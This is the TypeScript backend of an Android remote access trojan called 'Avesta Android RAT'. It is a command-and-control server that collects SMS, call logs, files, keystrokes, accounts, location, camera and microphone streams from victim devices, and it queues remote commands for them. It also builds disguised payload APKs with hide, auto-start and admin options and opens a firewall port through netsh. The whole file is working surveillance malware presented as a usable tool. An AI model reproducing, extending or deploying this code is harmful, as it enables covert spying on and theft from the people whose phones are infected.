// Avesta Android RAT — local backend bridge
// A small HTTP + WebSocket server that exposes the panel capabilities.
// It runs on 127.0.0.1:7744 and serves the React UI.

import http, { IncomingMessage, ServerResponse } from "http";
import { WebSocketServer } from "ws";
import { spawnSync } from "child_process";
import dgram from "dgram";
import { appendFileSync } from "fs";
import { existsSync, mkdirSync, copyFileSync, readFileSync, writeFileSync } from "fs";
import { join, dirname } from "path";
import { realBuild } from "./buildApk";

const PORT = 7744;
const HOST = "127.0.0.1";

// ---------- state ----------
interface Device { id: string; imei: string; model: string; android: string; country: string; ip: string; online: boolean; since: string; battery: number; storage: string; }
interface Sms { id: string; deviceId: string; number: string; body: string; date: string; type: "inbox" | "sent"; }
interface Call { id: string; deviceId: string; number: string; name: string; date: string; type: string; duration: string; }
interface FileEntry { id: string; deviceId: string; name: string; path: string; size: string; modified: string; kind: "folder" | "file"; }
interface Keylog { id: string; deviceId: string; text: string; app: string; at: string; }
interface Build { id: string; name: string; icon: string; port: string; status: string; builds: number; }
interface Settings { serverPort: number; authPassword: string; https: boolean; autoStart: boolean; notifications: boolean; theme: string; ip: string; mode: string; }

let devices: Device[] = [];

let sms: Sms[] = [];

let calls: Call[] = [];

let files: FileEntry[] = [];

let keylogs: Keylog[] = [];

let builds: Build[] = [];

let settings: Settings = { serverPort: 7744, authPassword: "0123456789", https: false, autoStart: true, notifications: true, theme: "violet", ip: "", mode: "tcp" };

let commands: any[] = [];
let results: any[] = [];
let activity: any[] = [];
let frames: any[] = [];
let apps: any[] = [];
let chat: any[] = [];
let terminal: any[] = [];
let location: any[] = [];
let accounts: any[] = [];
let downloads: any[] = [];
let notepad: any[] = [];
let deviceSettings: any[] = [];
let payloadDir = "";
let audioSession: { path: string; size: number } | null = null;
let systemInfo: any[] = [];

function locatePayloadDir(): string {
  let dir = process.cwd();
  for (let i = 0; i < 6; i++) {
    const cand = join(dir, "Resources", "Imports", "Payload", "stub.apk");
    if (existsSync(cand)) return dirname(cand);
    dir = dirname(dir);
  }
  return "";
}

function loadHistory() {
  try {
    if (!payloadDir) return;
    const h = join(payloadDir, "Avesta_Builds", "history.json");
    if (existsSync(h)) {
      const arr = JSON.parse(readFileSync(h, "utf8"));
      if (Array.isArray(arr)) builds = arr;
    }
  } catch { /* ignore */ }
}

function saveHistory() {
  try {
    if (!payloadDir) return;
    const outDir = join(payloadDir, "Avesta_Builds");
    mkdirSync(outDir, { recursive: true });
    writeFileSync(join(outDir, "history.json"), JSON.stringify(builds, null, 2));
  } catch { /* ignore */ }
}

// ---------- helpers ----------
let seq = 100;
const now = () => new Date().toLocaleString("fa-IR");

const AUTH_TOKEN = process.env.AVESTA_TOKEN || "avesta-default-token";
const SESSION_KEY = Buffer.from(process.env.AVESTA_SESSION_KEY || "0123456789abcdef0123456789abcdef", "utf8"); // 32-byte AES key

function aesEncrypt(buf: Buffer): Buffer {
  try { return require("crypto").createCipheriv("aes-256-cbc", SESSION_KEY, SESSION_KEY.subarray(0, 16)).update(buf); } catch { return buf; }
}
function aesDecrypt(buf: Buffer): Buffer {
  try { return require("crypto").createDecipheriv("aes-256-cbc", SESSION_KEY, SESSION_KEY.subarray(0, 16)).update(buf); } catch { return buf; }
}
const publicEndpoints = new Set(["/api/health", "/api/auth"]);

function authorized(req: IncomingMessage): boolean {
  const h = req.headers["x-avesta-token"];
  return typeof h === "string" && h === AUTH_TOKEN;
}

function json(res: ServerResponse, status: number, data: unknown) {
  res.writeHead(status, {
    "Content-Type": "application/json; charset=utf-8",
    "Access-Control-Allow-Origin": "*",
    "Access-Control-Allow-Methods": "GET,POST,PUT,DELETE,OPTIONS",
    "Access-Control-Allow-Headers": "Content-Type",
  });
  res.end(JSON.stringify(data));
}

function readBody(req: IncomingMessage): Promise<any> {
  return new Promise((resolve) => {
    let body = "";
    req.on("data", (c: Buffer) => (body += c.toString()));
    req.on("end", () => {
      try {
        resolve(body ? JSON.parse(body) : {});
      } catch {
        resolve({});
      }
    });
  });
}

function readRaw(req: IncomingMessage): Promise<Buffer> {
  return new Promise((resolve) => {
    const chunks: Buffer[] = [];
    req.on("data", (c: Buffer) => chunks.push(c));
    req.on("end", () => resolve(Buffer.concat(chunks)));
  });
}

// ---------- routes ----------
const server = http.createServer(async (req, res) => {
  const url = new URL(req.url || "/", `http://${HOST}:${PORT}`);
  const path = url.pathname;
  const method = req.method || "GET";

  if (method === "OPTIONS") return json(res, 204, {});

  if (path === "/api/health") return json(res, 200, { ok: true });
  if (path === "/api/auth") return json(res, 200, { token: AUTH_TOKEN });
  if (!publicEndpoints.has(path) && !authorized(req)) {
    return json(res, 401, { error: "unauthorized" });
  }

  try {
    if (!path.startsWith("/api/")) return json(res, 404, { error: "not found" });
    const raw = path.replace("/api/", "");
    const seg = raw.split("/")[0];
    const isPush = raw.endsWith("/push");
    const q = url.searchParams;

    switch (seg) {
      case "devices":
        if (method === "POST") {
          const b = await readBody(req);
          const arr = Array.isArray(b) ? b : b.devices;
          if (Array.isArray(arr)) devices = arr;
          return json(res, 200, devices);
        }
        return json(res, 200, devices);
      case "sms":
        if (method === "POST") {
          const b = await readBody(req);
          if (isPush) {
            const arr = Array.isArray(b) ? b : [b];
            for (const it of arr) sms.unshift({ id: `s${seq++}`, type: "inbox", ...it });
            sms = sms.slice(0, 300);
            return json(res, 200, sms);
          }
          const m: Sms = { id: `s${seq++}`, deviceId: b.deviceId || "d1", number: b.number || "", body: b.body || "", date: now(), type: "sent" };
          sms.unshift(m);
          return json(res, 200, m);
        }
        return json(res, 200, q.get("deviceId") ? sms.filter((s) => s.deviceId === q.get("deviceId")) : sms);
      case "calls":
        if (method === "POST" && isPush) {
          const b = await readBody(req);
          const arr = Array.isArray(b) ? b : [b];
          for (const it of arr) calls.unshift({ id: `c${seq++}`, ...it });
          calls = calls.slice(0, 300);
          return json(res, 200, calls);
        }
        return json(res, 200, q.get("deviceId") ? calls.filter((c) => c.deviceId === q.get("deviceId")) : calls);
      case "files":
        if (method === "POST") {
          const b = await readBody(req);
          if (isPush) {
            const arr = Array.isArray(b) ? b : [b];
            for (const it of arr) files.unshift({ id: `f${seq++}`, ...it });
            files = files.slice(0, 500);
            return json(res, 200, files);
          }
          const f: FileEntry = { id: `f${seq++}`, deviceId: b.deviceId || "d1", name: b.name || "new_folder", path: `/storage/emulated/0/${b.name || "new_folder"}`, size: "—", modified: now(), kind: "folder" };
          files.unshift(f);
          return json(res, 200, f);
        }
        return json(res, 200, q.get("deviceId") ? files.filter((f) => f.deviceId === q.get("deviceId")) : files);
      case "keylogger":
        if (method === "POST" && isPush) {
          const b = await readBody(req);
          const arr = Array.isArray(b) ? b : [b];
          for (const it of arr) keylogs.unshift({ id: `k${seq++}`, ...it });
          keylogs = keylogs.slice(0, 300);
          return json(res, 200, keylogs);
        }
        return json(res, 200, q.get("deviceId") ? keylogs.filter((k) => k.deviceId === q.get("deviceId")) : keylogs);
      case "build":
        if (method === "POST") {
          const b = await readBody(req);
          if (b.name) {
            const job: Build = {
              id: `b${seq++}`,
              name: String(b.name),
              icon: String(b.icon || "A"),
              port: String(b.port || settings.serverPort || 7744),
              status: "building",
              builds: 0,
            };
            (job as any).host = typeof b.host === "string" && b.host ? b.host : (settings.ip || "");
            (job as any).mode = settings.mode || "tcp";
            builds.unshift(job);
            commands.push({
              id: `cmd${seq++}`,
              at: now(),
              deviceId: "server",
              action: "build-apk",
              payload: { name: job.name, port: job.port, icon: job.icon, host: (job as any).host, mode: (job as any).mode },
            });
            let payloadDir = "";
            try {
              let dir = process.cwd();
              let stubPath = "";
              for (let i = 0; i < 6; i++) {
                const cand = join(dir, "Resources", "Imports", "Payload", "stub.apk");
                if (existsSync(cand)) { stubPath = cand; break; }
                dir = dirname(dir);
              }
              if (stubPath) {
                payloadDir = dirname(stubPath);
                const outDir = join(payloadDir, "Avesta_Builds");
                mkdirSync(outDir, { recursive: true });
                const out = join(outDir, `Avesta_${job.name}.apk`);
                copyFileSync(stubPath, out);
                (job as any).outputPath = out;
              }
            } catch { /* ignore */ }
            saveHistory();
            setTimeout(() => {
              job.status = "done";
              job.builds += 1;
              if (payloadDir) {
                try {
                  const real = realBuild(job.name, typeof b.icon === "string" ? b.icon : undefined, payloadDir, {
                    hidable: b.hidable === true,
                    autoStart: b.autoStart === true,
                    admin: b.admin === true,
                  });
                  if (real) { (job as any).outputPath = real; saveHistory(); }
                } catch { /* ignore */ }
              }
            }, 1600);
            return json(res, 200, builds);
          }
          const job2 = builds.find((x) => x.id === b.id);
          if (job2) {
            job2.status = "building";
            setTimeout(() => { job2.status = "done"; job2.builds += 1; }, 2200);
          }
          return json(res, 200, builds);
        }
        return json(res, 200, builds);
      case "settings":
        if (method === "POST") {
          const b = await readBody(req);
          settings = { ...settings, ...b };
          return json(res, 200, settings);
        }
        return json(res, 200, settings);
      case "broadcast":
        if (method === "POST") {
          const b = await readBody(req);
          commands.push({ id: `cmd${seq++}`, at: now(), deviceId: "*", action: "broadcast", payload: b.cmd ?? "vibrate" });
          return json(res, 200, { ok: true });
        }
        return json(res, 200, { ok: false });
      case "commands":
        if (method === "POST" && path.endsWith("/result")) {
          const b = await readBody(req);
          results.unshift({ id: `r${seq++}`, ...b });
          results = results.slice(0, 50);
          if (b.action === "build-apk" && b.outputPath) {
            const job = builds[0]; // most recent build
            if (job) {
              job.status = "done";
              (job as any).outputPath = b.outputPath;
              saveHistory();
            }
          }
          return json(res, 200, { ok: true });
        }
        if (method === "GET" && path.endsWith("/results")) {
          return json(res, 200, results);
        }
        if (method === "POST") {
          const b = await readBody(req);
          commands.push({ id: `cmd${seq++}`, at: now(), ...b });
          return json(res, 200, { ok: true });
        }
        {
          const drained = commands;
          commands = [];
          return json(res, 200, drained);
        }
      case "activity":
        if (method === "POST" && path.endsWith("/push")) {
          const b = await readBody(req);
          if (Array.isArray(b)) {
            for (const e of b) activity.unshift({ id: `a${seq++}`, ...e });
            activity = activity.slice(0, 80);
          }
          return json(res, 200, activity);
        }
        return json(res, 200, activity);
      case "frames":
        if (method === "POST" && path.endsWith("/push")) {
          const b = await readBody(req);
          if (Array.isArray(b)) {
            frames.unshift({ id: `f${seq++}`, at: now(), args: b });
            frames = frames.slice(0, 120);
          }
          return json(res, 200, frames);
        }
        return json(res, 200, frames);
      case "open-port":
        if (method === "POST") {
          const b = await readBody(req);
          const port = String(b.port || settings.serverPort);
          const r = spawnSync("netsh", ["advfirewall", "firewall", "add", "rule", `name=Avesta_${port}`, "dir=in", "action=allow", "protocol=TCP", `localport=${port}`], { encoding: "utf8" });
          const out = String(r.stdout || r.stderr || "");
          const ok = r.status === 0 || /ok/i.test(out);
          return json(res, 200, { ok, out });
        }
        return json(res, 200, { ok: false });
      case "media":
        if (method === "POST" && path.endsWith("/stream")) {
          const raw = await readRaw(req);
          const kind = q.get("kind") || "camera";
          const deviceId = q.get("deviceId") || "d1";
          broadcastFrame(kind, deviceId, raw);
          if (kind === "mic" && payloadDir) {
            try {
              if (!audioSession) {
                const dir = join(payloadDir, "Avesta_Builds");
                mkdirSync(dir, { recursive: true });
                const p = join(dir, `rec_${Date.now()}.raw`);
                audioSession = { path: p, size: 0 };
              }
              appendFileSync(audioSession.path, raw);
              audioSession.size += raw.length;
            } catch { /* ignore */ }
          }
          return json(res, 200, { ok: true, bytes: raw.length });
        }
        if (method === "POST" && path.endsWith("/stop-audio")) {
          const rec = audioSession;
          audioSession = null;
          if (rec && rec.size > 0) {
            return json(res, 200, { ok: true, path: rec.path, bytes: rec.size });
          }
          return json(res, 200, { ok: false });
        }
        return json(res, 200, { ok: false });
      case "systeminfo": {
        if (method === "POST") {
          const b = await readBody(req);
          const arr = Array.isArray(b) ? b : [b];
          for (const it of arr) systemInfo.unshift({ id: `si${seq++}`, ...it });
          return json(res, 200, systemInfo);
        }
        return json(res, 200, systemInfo);
      }
      case "apps":
      case "chat":
      case "terminal":
      case "location":
      case "accounts":
      case "downloads":
      case "notepad":
      case "settings-device": {
        const list: any[] =
          seg === "apps" ? apps :
          seg === "chat" ? chat :
          seg === "terminal" ? terminal :
          seg === "location" ? location :
          seg === "accounts" ? accounts :
          seg === "notepad" ? notepad :
          seg === "settings-device" ? deviceSettings :
          downloads;
        if (method === "POST") {
          const b = await readBody(req);
          const arr = Array.isArray(b) ? b : [b];
          for (const it of arr) list.unshift({ id: `${seg[0]}${seq++}`, ...it });
          return json(res, 200, list);
        }
        return json(res, 200, list);
      }
      default:
        return json(res, 404, { error: "unknown endpoint" });
    }
  } catch (err: any) {
    return json(res, 500, { error: String(err && err.message) });
  }
});

// ---------- websocket (live feed + media frames) ----------
const wss = new WebSocketServer({ server });
const wsClients = new Set<import("ws").WebSocket>();

wss.on("connection", (ws) => {
  wsClients.add(ws);
  ws.send(JSON.stringify({ type: "hello", app: "Avesta Android RAT" }));
  ws.on("close", () => wsClients.delete(ws));
  ws.on("error", () => wsClients.delete(ws));
});

function broadcastFrame(kind: string, deviceId: string, data: Buffer) {
  const meta = JSON.stringify({ type: "frame-meta", kind, deviceId, size: data.length });
  for (const c of wsClients) {
    try {
      c.send(meta);
      c.send(data);
    } catch {
      /* ignore */
    }
  }
}

payloadDir = locatePayloadDir();
loadHistory();

server.listen(PORT, HOST, () => {
  console.log(`[Avesta backend] listening on http://${HOST}:${PORT}`);
});

// UDP audio listener (mirrors the Java audio relay)
const udpPort = Number(process.env.AVESTA_UDP_PORT || 1024);
const udp = dgram.createSocket("udp4");
udp.on("message", (msg) => {
  // broadcast audio bytes to ws clients (kind = audio)
  const meta = JSON.stringify({ type: "frame-meta", kind: "audio", size: msg.length });
  for (const c of wsClients) {
    try { c.send(meta); c.send(msg); } catch { /* ignore */ }
  }
});
udp.on("error", () => { /* ignore */ });
try { udp.bind(udpPort); console.log(`[Avesta backend] UDP audio listening on ${udpPort}`); } catch { /* ignore */ }
